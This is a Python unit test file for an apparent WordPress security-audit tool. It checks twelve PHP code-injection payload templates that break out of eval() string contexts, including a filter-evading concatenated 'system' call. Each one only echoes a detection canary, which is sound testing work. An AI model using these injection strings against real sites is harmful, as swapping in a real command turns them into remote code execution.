"""Unit tests for the PHP eval payloads in the RCE class (2026-12-07).

12 PHP code-injection templates were added to BASE_TACTICS["rce"]
(wpaudit/mutations.py) for eval() / create_function() / assert()
sinks (CWE-94/95): the sink executes the input as PHP code, so the
payload IS PHP -- break out of the surrounding string (or run in
direct code context) and echo the RCE canary. Every template carries
WP-AUDIT-CANARY-RCE verbatim, so marker_for_tactic (binder.py) keys
the probe's marker check on it.

SAFE tests only: pure functions with dummy data. Nothing here sends
a request, touches a lab, or runs a probe/exploit.

Run:  python3 -m unittest tests.test_php_eval_templates -v   (from repo root)
"""

import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from wpaudit import mutations
from wpaudit.binder import marker_for_tactic
from wpaudit.settings import TACTICS_BUDGET_MAX

# The 12 PHP eval templates, verbatim (single-quote breakout x8,
# double-quote breakout x2, direct code context x2).
PHP_EVAL_TEMPLATES = [
    "'; echo WP-AUDIT-CANARY-RCE; //",
    "'; system('echo WP-AUDIT-CANARY-RCE'); //",
    "'; echo shell_exec('echo WP-AUDIT-CANARY-RCE'); //",
    "'; passthru('echo WP-AUDIT-CANARY-RCE'); //",
    "'; $f='system'; $f('echo WP-AUDIT-CANARY-RCE'); //",
    "'; ('sys'.'tem')('echo WP-AUDIT-CANARY-RCE'); //",
    "'; echo `echo WP-AUDIT-CANARY-RCE`; //",
    "'; assert('echo WP-AUDIT-CANARY-RCE'); //",
    '"; echo WP-AUDIT-CANARY-RCE; //',
    '"; system(\'echo WP-AUDIT-CANARY-RCE\'); //',
    "echo 'WP-AUDIT-CANARY-RCE';",
    "system('echo WP-AUDIT-CANARY-RCE');",
]


class TestPhpEvalTemplates(unittest.TestCase):
    def test_twelve_templates_present_with_canary(self):
        """All 12 PHP templates are in the rce class and each carries
        the canary verbatim (that is what marker detection keys on)."""
        rce = mutations.BASE_TACTICS["rce"]
        self.assertEqual(len(PHP_EVAL_TEMPLATES), 12)
        # 5 pre-existing shell-separator templates + 12 PHP templates.
        self.assertEqual(len(rce), 17)
        for template in PHP_EVAL_TEMPLATES:
            self.assertIn(template, rce)
            self.assertIn("WP-AUDIT-CANARY-RCE", template)

    def test_counts_grew_with_templates(self):
        """12 new templates -> rce 8,878 -> 58,484, total 132,125 ->
        181,731; the budget max tracks the new total."""
        self.assertEqual(mutations.count_tactics("rce"), 58484)
        self.assertEqual(mutations.count_tactics("all"), 181731)
        self.assertEqual(mutations.MAX_TACTICS_RANGE, 181731)
        self.assertEqual(TACTICS_BUDGET_MAX, 181731)
        total_templates = sum(len(v)
                              for v in mutations.BASE_TACTICS.values())
        self.assertEqual(total_templates, 84)

    def test_php_template_mutates(self):
        """generate_tactics("rce") yields the PHP templates and their
        mutants -- including a case_flip mutant (PHP function names
        are case-insensitive, so ECHO/SYSTEM stay valid code)."""
        base = PHP_EVAL_TEMPLATES[0]
        found_base = False
        found_case_flip = False
        for i, tactic in enumerate(mutations.generate_tactics("rce")):
            if i > 25000:  # pragma: no cover - safety cap
                break
            if tactic.get("base_template") != base:
                continue
            if not tactic.get("mutations"):
                found_base = True
                self.assertEqual(tactic["payload"], base)
            elif "case_flip" in tactic.get("mutations", []):
                if "ECHO" in tactic["payload"] or \
                        "SYSTEM" in tactic["payload"]:
                    found_case_flip = True
                    break
        self.assertTrue(found_base)
        self.assertTrue(found_case_flip)

    def test_marker_for_php_eval_tactic(self):
        """The probe's marker check keys on the verbatim canary in
        the payload -- and only the verbatim canary (a case-flipped
        one matches nothing, by design: it would not match the
        response either)."""
        self.assertEqual(
            marker_for_tactic(
                {"payload": "'; echo WP-AUDIT-CANARY-RCE; //",
                 "bug_class": "rce"}),
            "WP-AUDIT-CANARY-RCE")
        self.assertIsNone(
            marker_for_tactic(
                {"payload": "'; ECHO wp-audit-canary-rce; //",
                 "bug_class": "rce"}))


if __name__ == "__main__":
    unittest.main()
